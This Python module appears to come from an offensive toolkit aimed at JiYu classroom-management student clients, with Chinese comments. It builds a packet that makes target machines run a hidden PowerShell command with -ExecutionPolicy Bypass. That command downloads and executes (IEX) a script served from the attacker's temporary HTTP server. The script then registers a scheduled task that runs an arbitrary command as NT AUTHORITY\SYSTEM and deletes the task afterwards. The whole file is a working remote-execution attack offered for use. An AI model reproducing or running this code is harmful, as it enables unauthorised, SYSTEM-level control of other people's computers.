"""以系统权限执行远程命令：把命令注册成一次性计划任务。

远程命令通道一条报文只装得下一百多个字符，也不自带任何提权手段。要让命令以
SYSTEM 身份运行，做法与蓝屏、反弹终端一致：本机临时 HTTP 服务提供一段脚本，
下发的那条命令只负责取回并执行它；脚本把用户命令写进批处理文件，再注册一个
以 SYSTEM 运行的一次性计划任务并立即触发。

计划任务以 SYSTEM 身份注册需要调用方具备相应权限：目标端学生端以管理员或
SYSTEM 运行时才登记成功，普通用户令牌会被系统拒绝，命令本身仍按原样保留在
批处理里，便于失败后查看。执行输出写到批处理旁边的 ``out.txt``。
"""

import secrets
from base64 import b64encode
from threading import Lock

from NeoJiYuTrainer.Packets.Codec import pkg_sendlist
from NeoJiYuTrainer.Shared.HttpServer import ScriptHttpServer
from NeoJiYuTrainer.System.Net.Local import detect_local_ip

# 任务名固定，同一台目标上重复执行只留一个任务，跑完即删。
TASK_NAME = "JiYuElev"
# 脚本与输出都放公共目录：路径无空格，普通用户也有写权限。
WORK_DIR_NAME = "jyelev"
# 等任务跑完的上限：命令再慢也不至于卡住脚本，超时就照删任务。
TASK_WAIT_SECONDS = 20
# 轮询间隔：任务一结束就能收尾，短命令通常一秒内删掉任务。
TASK_POLL_MILLISECONDS = 500
SERVE_SECONDS = 300
WAIT_SECONDS = 30

# 排队中的多条命令各自保留服务到 TTL；不在创建新服务时关闭旧的，
# 否则前一条命令尚未取脚本的目标会下载失败。
_SERVERS = []
_SERVER_LOCK = Lock()


def elevated_script(command):
    """返回目标端执行的 PowerShell 脚本。

    命令正文按 UTF-16LE 转 base64 内嵌，脚本正文因此只有 ASCII 字符，
    目标端用 ``WebClient.DownloadString`` 取回时不会因代码页变成乱码。

    Args:
        command: 需要以系统权限执行的命令。

    Returns:
        str: 脚本全文。

    Raises:
        ValueError: 命令包含 NUL 字符。
    """
    if "\x00" in command:
        raise ValueError("命令不能包含 NUL 字符")
    encoded = b64encode(command.encode("utf-16le")).decode("ascii")
    lines = [
        "$ErrorActionPreference='Continue'",
        "$b='%s'" % encoded,
        "$cmd=[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($b))",
        "$dir=Join-Path $env:PUBLIC '%s'" % WORK_DIR_NAME,
        "New-Item -ItemType Directory -Force -Path $dir | Out-Null",
        "$bat=Join-Path $dir 'run.bat'",
        "$out=Join-Path $dir 'out.txt'",
        # 批处理用系统 ANSI 代码页写盘，中文命令才不会在任务里变成乱码。
        # 用括号包住整段命令，多行命令的每一行输出都进同一个文件。
        "$body='@echo off'+[char]13+[char]10+'('+[char]13+[char]10+$cmd+"
        "[char]13+[char]10+') >> \"'+$out+'\" 2>&1'+[char]13+[char]10",
        "[IO.File]::WriteAllText($bat,$body,[Text.Encoding]::Default)",
        # 记早一秒：LastRunTime 只精确到秒，留容差免得同秒启动被判成没跑过。
        "$created=(Get-Date).AddSeconds(-1)",
        # 起始时刻写死在过去，触发只靠 /Run：目标时钟与本机是否同步都不影响。
        # 不写 /SD，避免非 en-US 区域把 01/01/2000 解析成别的日期。
        "$create=& schtasks /Create /TN '%s' /SC ONCE /ST 00:00 "
        "/RL HIGHEST /RU 'NT AUTHORITY\\SYSTEM' /TR $bat /F 2>&1" % TASK_NAME,
        "if($LASTEXITCODE -ne 0){[IO.File]::WriteAllText($out,"
        "('schtasks create failed: '+($create -join ' ')),[Text.Encoding]::Default);exit}",
        "& schtasks /Run /TN '%s' | Out-Null" % TASK_NAME,
        # 用秒表而不是比时间戳判断超时：系统时钟被同步校正也不会影响等待。
        "$sw=[Diagnostics.Stopwatch]::StartNew()",
        "$probe=Get-Command Get-ScheduledTask -ErrorAction SilentlyContinue",
        "while($probe -and $sw.Elapsed.TotalSeconds -lt %d){" % TASK_WAIT_SECONDS,
        "  $task=Get-ScheduledTask -TaskName '%s' -ErrorAction SilentlyContinue"
        % TASK_NAME,
        # 状态不再是 Running 且本次确实启动过，就说明命令跑完了，立即收尾。
        "  if($task -and $task.State -ne 'Running' -and $task.LastRunTime -ge $created)"
        "{break}",
        "  Start-Sleep -Milliseconds %d" % TASK_POLL_MILLISECONDS,
        "}",
        # 老系统没有 ScheduledTasks 模块时退回短等待，保证任务来得及启动。
        "if(-not $probe){Start-Sleep -Milliseconds 1000}",
        "& schtasks /Delete /TN '%s' /F | Out-Null" % TASK_NAME,
    ]
    return "\n".join(lines) + "\n"


class ElevatedServer(ScriptHttpServer):
    """临时托管的 HTTP 服务：只回同一份脚本，被取走后等超时自关。

    Attributes:
        host: 目标用来回连的本机地址。
        command: 需要以系统权限执行的命令。
    """

    def __init__(self, host, command):
        """初始化服务。

        Args:
            host: 目标回连用的本机 IPv4 地址。
            command: 需要以系统权限执行的命令。
        """
        self.command = command
        self.script = elevated_script(command)
        # 每条命令一个随机脚本路径，避免固定 /e.ps1 被端口扫描提前取走。
        path = "/e-%s.ps1" % secrets.token_urlsafe(8)
        super().__init__(host, self.script, path, SERVE_SECONDS)

    @property
    def url(self):
        """返回目标下载脚本用的地址，未启动时端口为 0。"""
        return self.url_for()

    def wait(self, timeout=WAIT_SECONDS, expected=1):
        """等目标把脚本取走。

        Args:
            timeout: 最长等待秒数。
            expected: 需要取回脚本的不同目标数量。

        Returns:
            bool: 目标已取回脚本时为 True，超时或提前关闭时为 False。
        """
        return super().wait(timeout, expected)


def _running_server(target, command):
    """返回托管该命令的服务，命令变了就换一个。

    Args:
        target: 目标地址，用来挑目标回连得到的本机网卡。
        command: 需要以系统权限执行的命令。

    Returns:
        ElevatedServer: 已启动的服务。
    """
    host = detect_local_ip(target)
    with _SERVER_LOCK:
        _SERVERS[:] = [item for item in _SERVERS if not item.closed]
        for item in _SERVERS:
            if item.host == host and item.command == command:
                return item
        server = ElevatedServer(host, command)
        server.start()
        _SERVERS.append(server)
        return server


def elevated_command(target, command):
    """返回下发给目标的那条命令：取回脚本并立即执行。

    Args:
        target: 目标地址，用来挑目标能回连的本机地址。
        command: 需要以系统权限执行的命令。

    Returns:
        str: 一条可以直接走远程命令通道的命令。
    """
    url = _running_server(target, command).url
    return (
        "powershell -w hidden -ExecutionPolicy Bypass -c "
        "\"IEX((New-Object Net.WebClient).DownloadString('%s'))\"" % url
    )


def elevated_packets(target, command):
    """返回以系统权限执行命令所需的报文。

    Args:
        target: 目标地址，用来挑目标能回连的本机地址。
        command: 需要以系统权限执行的命令。

    Returns:
        list[list[int]]: 待发送的命令报文。
    """
    return [pkg_sendlist("-c", elevated_command(target, command))]


def payload_hint():
    """返回载荷说明的中文提示，供 DEBUG 日志使用。

    Returns:
        str: 形如「脚本由本机临时 HTTP 托管…；报文 1 条」。
    """
    return (
        "脚本由本机临时 HTTP 托管，目标取回后注册以 SYSTEM 运行的一次性计划任务"
        "并立即触发，执行输出写到公共目录的 out.txt；报文 1 条"
    )


def wait_for_elevated(timeout=WAIT_SECONDS, expected=1):
    """等目标取回脚本，供发完就退出的命令行使用。

    Args:
        timeout: 最长等待秒数。
        expected: 需要取回脚本的不同目标数量。

    Returns:
        bool: 目标已取回脚本时为 True。
    """
    with _SERVER_LOCK:
        server = next((item for item in reversed(_SERVERS) if not item.closed), None)
    return server is not None and server.wait(timeout, expected)
